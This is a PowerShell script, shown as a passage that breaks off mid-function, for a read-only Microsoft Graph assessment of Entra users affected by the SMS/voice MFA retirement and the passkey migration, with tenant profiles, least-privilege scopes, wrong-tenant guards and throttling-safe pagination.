#Requires -Version 7.4
<#
.SYNOPSIS
    Read-only assessment of users affected by Microsoft's Entra SMS/voice retirement and passkey migration.

.DESCRIPTION
    Correlates the Entra Authentication Methods Policy (AMP) scope for SMS and
    voice with the authentication-method registration report. It does not alter
    users, groups, policies, or authentication methods. Every Graph call is an
    HTTP GET.

    The report distinguishes policy targeting from actual method registration.
    This matters because a user can be targeted by policy but already have a
    passwordless method, or can have a phone-based method registered without
    appearing in the modern AMP scope (for example, via legacy per-user MFA).

    The registration campaign state is also reported, because Microsoft sets it
    to "Microsoft managed" for tenants in scope on September 1, 2026.

.PARAMETER TenantId
    Tenant GUID or verified domain. If omitted, the current Graph context is used,
    or an interactive sign-in is started without forcing a tenant. Always pass this
    when working across multiple tenants; it is what prevents the script from
    silently reusing a Graph session left over from a previous tenant.

.PARAMETER ClientId
    App registration (client) ID for unattended app-only authentication. Requires
    -CertificateThumbprint and -TenantId. Use this for multi-tenant sweeps.

.PARAMETER CertificateThumbprint
    Thumbprint of a certificate in the current user or local machine store, registered
    on the app registration. Client secrets are deliberately not supported.

.PARAMETER TenantProfile
    Name of a Tenant Profile: <name>.profile.psd1 in the Tenant Profile folder. Supplies TenantId,
    CustomerName, ClientId, CertificateThumbprint, ExcludeUpnPattern and TicketHistoryPath,
    so switching tenants is one choice. Any of those passed explicitly overrides the
    Tenant Profile for this run, and -Verbose names each override. A Tenant Profile holds no secrets.
    See examples/Example.profile.psd1.

.PARAMETER TenantProfilePath
    Full path to a Tenant Profile file, instead of a name. Cannot be combined with -TenantProfile.

.PARAMETER TenantProfileRoot
    Folder that holds Tenant Profiles. Defaults to $env:ENTRA_SMSVOICE_PROFILE_ROOT, then
    a folder named profiles beside this script.

.PARAMETER OutputPath
    CSV output path. Defaults to a timestamped file beside this script, or in the
    current directory when the script is run without a file path (dot-sourced or pasted).

.PARAMETER IncludeUnaffected
    Includes every enabled user in the CSV. By default, the CSV contains only
    migration candidates: users in SMS/voice policy scope or users with a
    phone-based authentication method registered.

    Set this when the question is passkey adoption rather than lockout risk. A user
    already off phone methods entirely is not a migration candidate and so is absent
    from the default export, which is correct for a work queue and wrong for counting
    who still needs a passkey. The PasskeyMethods column is blank for a user holding
    none, so one sort on it splits the tenant.

.PARAMETER HtmlReport
    Also writes a self-contained HTML client report beside the CSVs. Off by default: a run
    produces spreadsheets, which is what gets attached to a ticket and worked from.

.PARAMETER ExportTickets
    Also writes a PSA-importable ticket queue. Off by default: most teams raise their own
    tickets and attach the action list, which needs no extra switch.

.PARAMETER TicketHistoryPath
    Records which users have already had a ticket raised, so a re-run does not raise a
    second one for everyone who has not remediated yet. A user returns to the queue only
    if their risk band got worse. Defaults to a file beside the ticket CSV; if you write
    to dated output folders, point this at a stable path per customer or the history will
    not be found.

.PARAMETER IgnoreTicketHistory
    Ticket every actionable user regardless of previous runs. For rebuilding a queue that
    was lost, not for routine use.

.PARAMETER PassThru
    Emits the per-user assessment objects to the pipeline in addition to the summary.

.EXAMPLE
    # Assess a tenant. Writes two spreadsheets: the full assessment and the action list.
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -TenantId contoso.onmicrosoft.com

.EXAMPLE
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -TenantId contoso.onmicrosoft.com `
        -CustomerName "Contoso Manufacturing" -OutputPath D:\ClientEvidence\contoso.csv

.EXAMPLE
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -IncludeUnaffected -OutputPath C:\Reports\Entra-Migration.csv -Verbose

.EXAMPLE
    # Leave service and shared accounts out of the counts and the work queue.
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -TenantId contoso.onmicrosoft.com `
        -ExcludeUpnPattern '^svc-', '^shared-', '^noreply@'

.EXAMPLE
    # Assess the tenant saved in profiles\fabrikam.profile.psd1.
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -TenantProfile fabrikam -HtmlReport

.EXAMPLE
    # Unattended app-only run for a multi-tenant sweep
    .\Get-EntraSmsVoiceMigrationImpact.ps1 -TenantId 00000000-0000-0000-0000-000000000000 `
        -ClientId 11111111-1111-1111-1111-111111111111 `
        -CertificateThumbprint A1B2C3D4E5F60718293A4B5C6D7E8F9012345678 `
        -OutputPath C:\SecureReports\contoso.csv

.NOTES
    Required delegated Microsoft Graph scopes (all read-only):
      Policy.Read.All, AuditLog.Read.All, User.Read.All, GroupMember.Read.All

    Recommended least-privileged Entra role for the signed-in operator:
      Global Reader. Security Reader works unless a group holds a directory role: Microsoft
      requires Global Reader or Privileged Role Administrator to read PIM for Groups
      eligibility on a role-assignable group, and a refused read withholds the
      actionable no-passkey exports.

    Data source limitations:
      - userRegistrationDetails does not return disabled users. This script reads
        accountEnabled separately and assesses enabled users only.
      - The registration report has reporting latency. OldestReportRowUtc is reported in
        the summary so the age of the evidence is visible.
      - Entra does not store "SMS" and "voice" as separate registrations. It stores a
        phone number with a type, and the type determines capability. mobilePhone can
        serve both SMS and voice; officePhone is voice-only. There is no clean split.
      - Legacy per-user MFA service settings are not read. Users enabled for SMS/voice
        there are also in scope for the retirement. See docs/Microsoft-Migration-Background.md.

    References:
      https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement
      https://learn.microsoft.com/graph/api/authenticationmethodsroot-list-userregistrationdetails
#>

[CmdletBinding(DefaultParameterSetName = 'Delegated')]
param(
    # Tenant Profile selection. A Tenant Profile supplies the tenant, the customer and how to sign
    # in; the explicit parameters below override it for one run. The two Tenant Profile sets make
    # -TenantId, -ClientId and -CertificateThumbprint optional, since the Tenant Profile has them.
    [Parameter(Mandatory, ParameterSetName = 'TenantProfile')]
    [ArgumentCompleter({
            # Positional rather than a param block: the completer contract passes five
            # arguments and this needs three, and unused named ones fail PSScriptAnalyzer.
            $wordToComplete = $args[2]; $commandAst = $args[3]; $fakeBoundParameters = $args[4]
            # Same folder precedence as Get-TenantProfileRoot, inlined because the helper is
            # not loaded while the shell is completing a command line.
            $root = if ($fakeBoundParameters.ContainsKey('TenantProfileRoot')) { $fakeBoundParameters.TenantProfileRoot }
            elseif ($env:ENTRA_SMSVOICE_PROFILE_ROOT) { $env:ENTRA_SMSVOICE_PROFILE_ROOT }
            else { Join-Path (Split-Path -Parent $commandAst.CommandElements[0].Extent.Text) 'profiles' }
            if (Test-Path -LiteralPath $root -PathType Container) {
                Get-ChildItem -LiteralPath $root -File -Filter '*.profile.psd1' |
                    ForEach-Object { $_.Name -replace '\.profile\.psd1$', '' } |
                    Where-Object { $_ -like "$wordToComplete*" } |
                    Sort-Object
            }
        })]
    # The name is validated by Import-TenantProfile (Test-TenantProfileName), the one place
    # that rule lives; a param attribute cannot call the helper, which loads after binding.
    [string]$TenantProfile,

    [Parameter(Mandatory, ParameterSetName = 'TenantProfilePath')]
    [string]$TenantProfilePath,

    [Parameter(ParameterSetName = 'TenantProfile')]
    [string]$TenantProfileRoot,

    [Parameter(ParameterSetName = 'Delegated')]
    [Parameter(Mandatory, ParameterSetName = 'AppOnly')]
    [Parameter(ParameterSetName = 'TenantProfile')]
    [Parameter(ParameterSetName = 'TenantProfilePath')]
    [string]$TenantId,

    # App-only authentication. Certificate-based only; client secrets are deliberately
    # not supported, because a secret that can read tenant identity posture across 90+
    # customers is a credential that should not exist in a script parameter.
    [Parameter(Mandatory, ParameterSetName = 'AppOnly')]
    [Parameter(ParameterSetName = 'TenantProfile')]
    [Parameter(ParameterSetName = 'TenantProfilePath')]
    [ValidatePattern('^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$')]
    [string]$ClientId,

    [Parameter(Mandatory, ParameterSetName = 'AppOnly')]
    [Parameter(ParameterSetName = 'TenantProfile')]
    [Parameter(ParameterSetName = 'TenantProfilePath')]
    [ValidatePattern('^[0-9a-fA-F]{40}$')]
    [string]$CertificateThumbprint,

    # Defaults to a timestamped file beside the script, with -CustomerName folded into the
    # filename when supplied. Computed after the param block so it can see -CustomerName.
    [Parameter()]
    [string]$OutputPath,

    [Parameter()]
    [switch]$IncludeUnaffected,

    # Skips the legacy per-user MFA read. On by default, and this exists to turn it off.
    #
    # It was opt-in until a real tenant showed what that produced: an action list of nine
    # users, every row identical, every NextStep saying "go and check the legacy portal
    # yourself" -- because without the read the Moderate band cannot tell a live sign-in
    # path from a stale registration. Nine rows of homework is not an action list.
    #
    # The read costs one batched Graph call per twenty users and no extra permission: it
    # is Policy.Read.All, which this script already requests, with Global Reader as a
    # supported role. The only argument for opt-in was that the endpoint is beta, and that
    # does not outweigh shipping an assessment that cannot answer its own Moderate band.
    #
    # A total failure of the read is survivable and reported -- every row says
    # (unreadable) and the summary counts them -- so the default cannot silently mislead.
    [Parameter()]
    [switch]$SkipLegacyPerUserMfa,

    # Writes a .ps1 of remediation commands beside the CSVs, for review and manual running.
    # The assessment still writes nothing to any tenant: this produces a file, and the file
    # refuses to run until a person reads it and deletes a throw at the top.
    [Parameter()]
    [switch]$ExportFixScript,

    # Regular expressions matched against the UPN. A user who matches is marked Excluded
    # and drops out of every count, the action list, the tickets, and the report.
    #
    # A tenant targeting All users surfaces every shared mailbox, sync account, and service
    # account as a migration candidate. They are in scope and nobody signs into them
    # interactively, so ticketing them wastes an afternoon. The naming convention that makes
    # them obvious is local to an estate and cannot be guessed, so it is a parameter.
    #
    # Validated at binding: an unanchored typo that fails to compile should stop the run
    # before any tenant is contacted, not halfway through the row loop.
    [Parameter()]
    [ValidateScript({
            foreach ($pattern in $_) {
                if ([string]::IsNullOrWhiteSpace($pattern)) {
                    throw 'An -ExcludeUpnPattern entry is empty. An empty pattern matches every user.'
                }
                try { [void][regex]::new($pattern) }
                catch { throw "-ExcludeUpnPattern entry '$pattern' is not a valid regular expression: $($_.Exception.Message)" }
            }
            $true
        })]
    [string[]]$ExcludeUpnPattern,

    [Parameter()]
    [string]$CustomerName,

    # Also writes the self-contained HTML client report. Off by default: a run produces
    # spreadsheets, because that is what gets attached to a ticket and worked from. The
    # HTML is for when you want something to hand a client directly.
    [Parameter()]
    [switch]$HtmlReport,

    # Writes a PSA-importable ticket queue. Off by default: most teams raise their own
    # tickets and attach the action list, which needs no extra switch.
    [Parameter()]
    [switch]$ExportTickets,

    [Parameter()]
    [ValidateRange(1, 500)]
    [int]$MaxIndividualTickets = 50,

    # Users already ticketed by a previous run, so a re-run does not raise a second ticket
    # for everyone who has not remediated yet. Defaults to a file beside the ticket CSV.
    # If you write to dated output folders, point this at a stable path per customer or the
    # history will not be found. Pass -IgnoreTicketHistory to deliberately re-raise.
    [Parameter()]
    [string]$TicketHistoryPath,

    [Parameter()]
    [switch]$IgnoreTicketHistory,

    # Output files are restricted to the file owner and local Administrators by default.
    # Use this only where the filesystem rejects ACL changes and you control access another way.
    [Parameter()]
    [switch]$SkipAclHardening,

    [Parameter()]
    [switch]$PassThru
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# When -OutputPath is not given, the default is computed AFTER the Graph connection, not
# here: it is named from the tenant actually connected to, and that is not known yet.
# See Get-DefaultOutputPath and the call after Connect-AssessmentGraph.

# Graph endpoints are declared once so the read-only surface of this script is auditable at a glance.
$script:GraphBase = 'https://graph.microsoft.com/v1.0'

# Beta is used for exactly one thing: reading legacy per-user MFA state, which has no v1.0
# equivalent. Kept behind -IncludeLegacyPerUserMfa so the default run stays on v1.0 only,
# and named separately so the beta surface of this script is one line to audit.
$script:GraphBeta = 'https://graph.microsoft.com/beta'

# The two non-verdicts the PerUserMfaState column can carry. Both are deliberately not
# blank: an empty cell in a spreadsheet reads as "no", and "no" is exactly the answer this
# column must never give when it does not know.
# The Global Administrator role. For built-in roles the definition id IS the template id,
# the same in every tenant, so it can be matched without reading role definitions:
# https://learn.microsoft.com/entra/identity/role-based-access-control/permissions-reference#all-roles
$script:GlobalAdminRoleId = '62e90394-69f5-4237-9190-012177145e10'

# The two retirement dates, as the per-user RetirementDate column spells them. Microsoft
# gives active Global Administrators and external users until 2027-07-01; everyone else,
# internal guests and PIM-eligible-but-not-activated Global Administrators included, meets
# the blocking prompt on 2027-02-01. The SMS and voice retirement FAQ:
# https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-faq
$script:RetirementDateStandard = '2027-02-01'
$script:RetirementDateLater = '2027-07-01'

$script:PerUserMfaNotChecked = '(not checked)'
$script:PerUserMfaUnreadable = '(unreadable)'

# Same rule as PerUserMfaState: never blank. An empty cell in a spreadsheet column called
# DaysSinceLastSignIn reads as zero, which is the opposite of what no data means.
# Not '(never)': Microsoft keeps interactive sign-in history back to April 2020 only, so
# an absent record means "never, or not since April 2020". Both are six years idle and
# treated the same here, but the column should not assert the stronger claim.
$script:SignInAgeNever = '(none recorded)'
$script:SignInAgeUnavailable = '(not available)'

# Past this, an account on a work queue is more likely a missed leaver than a person to
# chase. Not a hard rule and not used to drop anybody -- it only annotates and counts.
$script:StaleSignInDays = 90

# Every value userDefaultAuthenticationMethod can hold, which is a different enum from
# methodsRegistered's usageAuthMethod: a preferred voice call is spelled voiceMobile here,
# not mobileCall. Declared once so the phone test below and the tenant-wide count in the
# summary cannot drift apart as Microsoft extends the enum.
# Both generations of spellings, for the same reason $phoneMethods carries both. A live
# tenant returned 'PhoneAppNotification' and 'Fido2' here rather than the documented 'push'
# and a passkey value -- these are the old StrongAuthenticationMethod names, and Graph
# still hands them back. Matching only the documented set means a user whose default is
# 'OneWaySMS' is not counted as defaulting to SMS, which is the exact question this signal
# was added to answer.
$script:PreferredMethodValues = @(
    'push', 'oath', 'voiceMobile', 'voiceAlternateMobile', 'voiceOffice', 'sms', 'none'
    'PhoneAppNotification', 'PhoneAppOTP', 'OneWaySMS'
    'TwoWayVoiceMobile', 'TwoWayVoiceAlternateMobile', 'TwoWayVoiceOffice'
)

# Group display names are resolved once and reused; the same exclusion group is commonly
# referenced by both the SMS and voice method configurations.
$script:GroupNameCache = @{}

function ConvertTo-ConsoleSafeText {
    # Policy, strength and group names are typed by whoever administers the customer tenant,
    # and the console is where a technician reads the verdict. An ESC in a name is a terminal
    # escape sequence (recolor, rewrite the line above, retitle the window); a newline or
    # U+2028 forges a fake line such as a green "NO enabled policy" being absent; bidi
    # overrides reorder what is shown. Each becomes U+FFFD so the tampering stays visible
    # instead of silently vanishing. Display only: the CSVs keep the raw value.
    param([AllowNull()][AllowEmptyString()][string]$Text)
    if ([string]::IsNullOrEmpty($Text)) { return $Text }
    return [regex]::Replace($Text, '[\p{Cc}\u2028\u2029\u200E\u200F\u202A-\u202E\u2066-\u2069]', [string][char]0xFFFD)
}

# Tenant Profile loading and tenant-identifier validation live in one shared file that a
# client can audit once (docs/adr/0001-shared-tenant-profile-helper.md). It only defines functions.
$tenantProfileHelper = if ($PSScriptRoot) { Join-Path $PSScriptRoot 'EntraSmsVoice.TenantProfile.ps1' } else { $null }
if (-not $tenantProfileHelper -or -not (Test-Path -LiteralPath $tenantProfileHelper -PathType Leaf)) {
    throw 'EntraSmsVoice.TenantProfile.ps1 was not found beside this script. Copy it alongside Get-EntraSmsVoiceMigrationImpact.ps1 and run the script from its file, not pasted into a console.'
}
. $tenantProfileHelper

# A Tenant Profile fills in whatever was not passed explicitly. An explicit parameter wins, and
# Merge-TenantProfileSetting says so under -Verbose. Everything downstream keeps reading
# the same variables it always has, so the rest of the script does not know or care
# whether a value came from a Tenant Profile.
$script:TenantProfileName = $null
if ($PSCmdlet.ParameterSetName -in @('TenantProfile', 'TenantProfilePath')) {
    $loadedProfile = if ($PSCmdlet.ParameterSetName -eq 'TenantProfile') {
        Import-TenantProfile -Name $TenantProfile -Root $TenantProfileRoot -SkipAclHardening:$SkipAclHardening
    }
    else {
        Import-TenantProfile -Path $TenantProfilePath -SkipAclHardening:$SkipAclHardening
    }

    $explicit = @{}
    foreach ($key in $script:TenantProfileSettingKeys) {
        if ($PSBoundParameters.ContainsKey($key)) { $explicit[$key] = $PSBoundParameters[$key] }
    }
    $settings = Merge-TenantProfileSetting -TenantProfile $loadedProfile -Parameter $explicit -Mode Single

    # Assigned only when set: these variables keep their [ValidatePattern] attributes from
    # the param block, and an empty string would fail them.
    $TenantId = $settings.TenantId
    $CustomerName = $settings.CustomerName
    if ($settings.ClientId) { $ClientId = $settings.ClientId }
    if ($settings.CertificateThumbprint) { $CertificateThumbprint = $settings.CertificateThumbprint }
    if (@($settings.ExcludeUpnPattern).Count -gt 0) { $ExcludeUpnPattern = @($settings.ExcludeUpnPattern) }
    if ($settings.TicketHistoryPath) { $TicketHistoryPath = $settings.TicketHistoryPath }
    $script:TenantProfileName = $settings.TenantProfile

    # Merge-TenantProfileSetting has already refused a ClientId without a thumbprint, or the reverse.
    Write-Host "Using Tenant Profile '$(ConvertTo-ConsoleSafeText $script:TenantProfileName)' ($(ConvertTo-ConsoleSafeText $CustomerName))." -ForegroundColor Cyan
}

# Parameter-set detection is done once here rather than via $PSCmdlet, which is not
# addressable from inside the plain functions below. A Tenant Profile can supply the thumbprint,
# so this asks whether one is set rather than whether one was typed.
$script:IsAppOnly = -not [string]::IsNullOrEmpty($CertificateThumbprint)

function Get-PropertyValue {
    # StrictMode Latest throws on missing properties. Graph omits properties rather than
    # returning nulls, so every read of a Graph payload goes through this accessor.
    param($Object, [Parameter(Mandatory)][string]$Name)

    if ($null -eq $Object) { return $null }
    $property = $Object.PSObject.Properties[$Name]
    if ($property) { return $property.Value }
    return $null
}

function Assert-GraphDependency {
    if (-not (Get-Module -ListAvailable -Name Microsoft.Graph.Authentication)) {
        throw @'
Microsoft.Graph.Authentication is required but is not installed.
Install it for the current user with:
  Install-Module Microsoft.Graph.Authentication -Scope CurrentUser
'@
    }
    Import-Module Microsoft.Graph.Authentication -ErrorAction Stop
}

function Test-RowFlag {
    # Whether a row's boolean-ish column is true, for a row that may have been through a CSV.
    #
    # [bool] is the trap. `[bool]'False'` is $true, because a non-empty string is truthy --
    # so `[bool]$_.BlockedAtRetirement` was correct on an in-memory row and silently always
    # true on the same row imported from a CSV, which made the blocked-users-first sort a
    # no-op for anyone piping an exported file back in. Comparing the string form works for
    # both, since [string]$true is 'True'.
    param([AllowNull()]$Value)
    return ([string]$Value) -eq 'True'
}

function Get-SignInAgeSortKey {
    # Days as a number for ordering, or int.MaxValue for any marker.
    #
    # Parsed rather than type-tested. The same row is an int in memory and a string once it
    # has been through a CSV, so `-is [int]` sorted the two paths differently and the
    # published sample stopped matching what the function generates -- a drift the samples
    # test exists to catch, and did.
    param([AllowNull()]$Value)

    $parsed = 0
    if ([int]::TryParse([string]$Value, [ref]$parsed)) { return $parsed }
    return [int]::MaxValue
}

function Get-SignInAge {
    <#
    .SYNOPSIS
        Whole days since a user last signed in, or a marker saying why there is no number.
    .DESCRIPTION
        Answers the question a technician asks first about a name on a work queue: is this
        a person, or an account nobody has used since a leaver process missed it. A row
        saying "last signed in 400 days ago" is a deprovisioning ticket, not a passkey one.

        lastSuccessfulSignInDateTime is preferred over lastSignInDateTime because the
        latter records attempts, including failures, so a locked-out ex-employee whose old
        phone keeps retrying looks active. Falls back to it when the newer property is
        absent, since Microsoft did not backfill it.
    #>
    param(
        [AllowNull()]$SignInActivity,
        [Parameter(Mandatory)][datetime]$Now
    )

    # Graph omits signInActivity entirely for a user with no recorded sign-in, so an absent
    # object here is an answer rather than a gap -- the caller handles the real gap, which
    # is the tenant not being licensed to report sign-in activity at all.
    if ($null -eq $SignInActivity) { return $script:SignInAgeNever }

    $stamp = Get-PropertyValue $SignInActivity 'lastSuccessfulSignInDateTime'
    if (-not $stamp) { $stamp = Get-PropertyValue $SignInActivity 'lastSignInDateTime' }
    if (-not $stamp) { return $script:SignInAgeNever }

    try { $when = [datetime]$stamp } catch { return $script:SignInAgeUnavailable }
    # Whole days elapsed, truncated: TotalDays cast to [int] rounded 89.5 days up to 90 and
    # flagged a user STALE while still inside the StaleSignInDays window.
    return [math]::Max(0, ($Now - $when.ToUniversalTime()).Days)
}

# Resolve-TenantIdentifier lives in EntraSmsVoice.TenantProfile.ps1, loaded above.

function Get-SafeFileLabel {
    # Anything operator-supplied or tenant-derived is untrusted before it reaches a path:
    # strip path characters and traversal, collapse whitespace, refuse to return a
    # component that could climb out of the folder it names.
    param([string]$Value)

    if ([string]::IsNullOrWhiteSpace($Value)) { return '' }
    $safe = ($Value -replace '[\\/:*?"<>|]', '_') -replace '\s+', '-'
    return [System.IO.Path]::GetFileName($safe.Trim().Trim('.'))
}

function Get-DefaultOutputPath {
    # reports\<tenant>\<tenant>_<date>.csv -- a folder per tenant, files named from the
    # tenant rather than a timestamp, because "which of these five numbered files is the
    # one I attach to this client's ticket" is a question nobody should be answering.
    #
    # The label is the best human name available: -CustomerName when given, otherwise the
    # domain of the signed-in account, otherwise a domain passed as -TenantId, and only
    # then the tenant GUID. Date, not time: a re-run the same day replaces that day's
    # files, which is what a correction run is for; different days sit side by side.
    #
    # Everything lands under reports\ because .gitignore excludes that folder wholesale --
    # live tenant evidence must never be committable no matter what the tenant is called.
    param(
        [string]$CustomerName,
        [string]$Account,
        [string]$TenantId,
        [Parameter(Mandatory)][string]$TenantGuid,
        [Parameter(Mandatory)][string]$BaseDirectory,
        [Parameter(Mandatory)][datetime]$RunDate,
        # A Tenant Profile name. When set it names the folder and files instead of the
        # customer: several tenants of one customer share a CustomerName, and would
        # otherwise overwrite each other's same-day files (docs/adr/0002-profile-sweep-folders-by-profile-name.md).
        [string]$TenantProfileName
    )

    $label = Get-SafeFileLabel $TenantProfileName
    if (-not $label) { $label = Get-SafeFileLabel $CustomerName }
    if (-not $label -and $Account -match '@') {
        $label = Get-SafeFileLabel (($Account -split '@')[-1])
    }
    if (-not $label -and $TenantId -and
        $TenantId -notmatch '^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$' -and
        $TenantId -notin @('common', 'organizations', 'consumers')) {
        $label = Get-SafeFileLabel $TenantId
    }
    if (-not $label) { $label = $TenantGuid }

    # Dated by the operator's own calendar day, not the UTC one. A run at 18:30 in Chicago
    # is a 00:30 UTC run the next day; naming it for tomorrow put an evening correction run
    # beside the morning's file instead of replacing it, and dated a ticket attachment a
    # day the operator had not reached yet. A UTC instant is converted here so callers can
    # keep passing the run's UTC start time; anything else is taken as already local.
    $day = if ($RunDate.Kind -eq [System.DateTimeKind]::Utc) { $RunDate.ToLocalTime() } else { $RunDate }

    $folder = Join-Path -Path $BaseDirectory -ChildPath (Join-Path 'reports' $label)
    return Join-Path -Path $folder -ChildPath ('{0}_{1:yyyy-MM-dd}.csv' -f $label, $day)
}

function Connect-AssessmentGraph {
    # Reads $TenantId, $ClientId and $CertificateThumbprint straight out of the script's
    # param block rather than taking them as parameters, and that is deliberate. This is
    # the script's own connect step: it is called once, from one place, and is meaningless
    # anywhere else. Every other function that touched ambient state was doing it by
    # accident and has been given real parameters; tests/RepoHygiene.Tests.ps1 keeps it
    # that way and names this function as the one allowed exception.
    #
    # Least-privilege read permissions only. Nothing here grants write access to any object.
    # Delegated: these are requested as scopes.
    # App-only: the same six must be granted as APPLICATION permissions on the app registration.
    $requiredScopes = @(
        # Not narrowable to Policy.Read.AuthenticationMethod, with or without
        # -SkipLegacyPerUserMfa. The authentication methods policy and the authentication
        # strengths would be satisfied by that scope, but Microsoft documents
        # Policy.Read.All as the only permission for listing Conditional Access policies:
        #   https://learn.microsoft.com/graph/api/conditionalaccessroot-list-policies
        # and as the least-privileged one for the per-user MFA state:
        #   https://learn.microsoft.com/graph/api/authentication-get?view=graph-rest-beta
        # Policy.Read.ConditionalAccess looks like the narrower fit and is not: it is
        # documented for the applied-policy details inside sign-in logs, not for the policy
        # list. Dropping this scope would leave MFA enforcement unassessed on every run.
        'Policy.Read.All'
        'AuditLog.Read.All'
        'User.Read.All'
        'GroupMember.Read.All'

        # Reads who holds a Microsoft Entra directory role, so privileged accounts can be
        # held out of the bulk registration exports and worked separately.
        #
        # One scope rather than two: Microsoft documents RoleManagement.Read.Directory as
        # the least-privileged permission for /roleManagement/directory/roleAssignments,
        # and it also satisfies the role eligibility instances, where the narrower
        # RoleEligibilitySchedule.Read.Directory would otherwise be a second consent item
        # for the same question. Read-only, and it grants nothing over any other object.
        'RoleManagement.Read.Directory'

        # PIM for Groups: who is ELIGIBLE to become a member or owner of a group that holds
        # a directory role. Microsoft documents this as the least-privileged permission for
        # /identityGovernance/privilegedAccess/group/eligibilityScheduleInstances, and no
        # scope already requested satisfies that endpoint. Read-only. For role-assignable
        # groups the signed-in user must also be Global Reader or Privileged Role
        # Administrator -- Security Reader alone is refused, and a refusal withholds the
        # actionable exports rather than guessing.
        'PrivilegedEligibilitySchedule.Read.AzureADGroup'
    )

    if ($script:IsAppOnly) {
        # Unattended path for multi-tenant sweeps. Always disconnects first: a reused context
        # is how one customer's identity posture ends up in another customer's evidence folder.
        Disconnect-MgGraph -ErrorAction SilentlyContinue | Out-Null
        Connect-MgGraph -TenantId $TenantId -ClientId $ClientId `
            -CertificateThumbprint $CertificateThumbprint -NoWelcome -ErrorAction Stop | Out-Null
    }
    else {
        $context = Get-MgContext -ErrorAction SilentlyContinue
        $currentScopes = if ($context) { @(Get-PropertyValue $context 'Scopes') } else { @() }
        $hasScopes = $context -and (@($requiredScopes | Where-Object { $_ -notin $currentScopes }).Count -eq 0)

        # A stale session from a previous tenant is the most common cross-tenant reporting error,
        # so an explicit -TenantId must match the live context or a fresh sign-in is forced.
        #
        # Matched on the tenant ID only. A domain passed as -TenantId cannot be compared with
        # the context's tenant GUID, so it always signs in fresh. It used to be accepted when
        # the signed-in account's name ended in that domain -- but a guest (B2B) session is
        # exactly that: alice@contoso.com signed in to a DIFFERENT customer's tenant. Reusing
        # it read that other tenant and filed the result under this customer's name.
        $correctTenant = (-not $TenantId) -or ($context -and ($context.TenantId -eq $TenantId))

        if (-not ($hasScopes -and $correctTenant)) {
            $connect = @{ Scopes = $requiredScopes; NoWelcome = $true }
            if ($TenantId) { $connect.TenantId = $TenantId }
            Connect-MgGraph @connect | Out-Null
        }
    }

    $finalContext = Get-MgContext
    if (-not $finalContext) { throw 'Microsoft Graph connection was not established.' }

    $identity = if ($script:IsAppOnly) { "app $ClientId" } else { [string](Get-PropertyValue $finalContext 'Account') }

    # Hard guard against reporting the wrong customer. If an explicit -TenantId was supplied
    # and the established context does not match it, stop rather than write a mislabeled CSV.
    if ($TenantId -and $TenantId -match '^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$' -and $finalContext.TenantId -ne $TenantId) {
        throw "Connected tenant $($finalContext.TenantId) does not match requested tenant $TenantId. Aborting to avoid a mislabeled report."
    }

    Write-Host "Connected tenant: $($finalContext.TenantId) as $(ConvertTo-ConsoleSafeText $identity)" -ForegroundColor Cyan
    return $finalContext
}

function Invoke-GraphGet {
    # Single GET with bounded exponential backoff. Graph throttles report and directory
    # endpoints aggressively at multi-thousand-user scale; an unhandled 429 halfway through
    # pagination produces a silently incomplete assessment, which is worse than a slow one.
    param(
        [Parameter(Mandatory)][string]$Uri,
        [ValidateRange(1, 10)][int]$MaxAttempts = 5
    )

    $attempt = 0
    while ($true) {
        $attempt++
        try {
            return Invoke-MgGraphRequest -Method GET -Uri $Uri -OutputType PSObject -ErrorAction Stop
        }
        catch {
            $status = $null
            $responseProperty = $_.Exception.PSObject.Properties['Response']
            if ($responseProperty -and $responseProperty.Value) {
                $status = [int]$responseProperty.Value.StatusCode
            }

            # Only transient server-side conditions are retried. 401/403/404 fail fast.
            if ($attempt -ge $MaxAttempts -or $status -notin @(429, 503, 504)) { throw }

            $delaySeconds = [math]::Min(60, [math]::Pow(2, $attempt))
            Write-Verbose "Graph returned HTTP $status for $Uri. Retry $attempt of $MaxAttempts in $delaySeconds second(s)."
            Start-Sleep -Seconds $delaySeconds
        }
    }
}

function Get-GraphCollection {
    # Follows @odata.nextLink to completion. Partial pagination is treated as a hard failure
    # by Invoke-GraphGet rather than being swallowed into a short result set.
    param(
        [Parameter(Mandatory)][string]$Uri,
        # 20,000 pages at the $top=999 this script asks for is roughly twenty million
        # objects -- far past any tenant, and far short of running all night.
        [ValidateRange(1, 1000000)][int]$MaxPages = 20000
    )

    # The loop condition is a value the server controls, so it gets a bound and a cycle
    # check. A nextLink pointing back at the page that produced it -- a $skiptoken the
    # endpoint did not honour, or a gateway that rewrote the URL -- otherwise spins here
    # forever, adding a page of duplicates to $items on every pass until the process runs
    # out of memory. During an unattended ninety-tenant sweep that is not a slow run; it is
    # a sweep that never finishes and never says why.
    #
    # Both guards throw rather than returning what was collected so far: a short result set
    # that looks complete is exactly the silent undercount this function exists to avoid.
    $items = [System.Collections.Generic.List[object]]::new()
    $seen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $next = $Uri
    $page = 0

    # Where every following page must come from: the same HTTPS host and port as the first
    # request, which this script builds from $script:GraphBase. A next-page link is a value
    # the server supplies and is followed verbatim, so it is checked rather than trusted.
    #
    # Not a credential question. Microsoft.Graph.Authentication 2.41.2 was observed to
    # attach the token only to the Graph hosts it knows, to refuse plain HTTP to them, and
    # to drop the token when a Graph response redirects elsewhere. It does still SEND the
    # request to any other host, though, and whatever comes back would be read here as this
    # tenant's data -- an empty role list from the wrong server would make everyone look
    # unprivileged. Matching the first request's origin rather than a hard-coded host keeps
    # this correct for whichever Graph endpoint the base URI names.
    $origin = $null
    [void][System.Uri]::TryCreate($Uri, [System.UriKind]::Absolute, [ref]$origin)

    while ($next) {
        if (-not $seen.Add([string]$next)) {
            throw "Graph pagination looped: $next was returned as the next page of itself. Aborting rather than reporting a partial result as complete."
        }

        $page++
        if ($page -gt $MaxPages) {
            throw "Graph pagination exceeded $MaxPages pages for $Uri. Aborting rather than reporting a partial result as complete."
        }

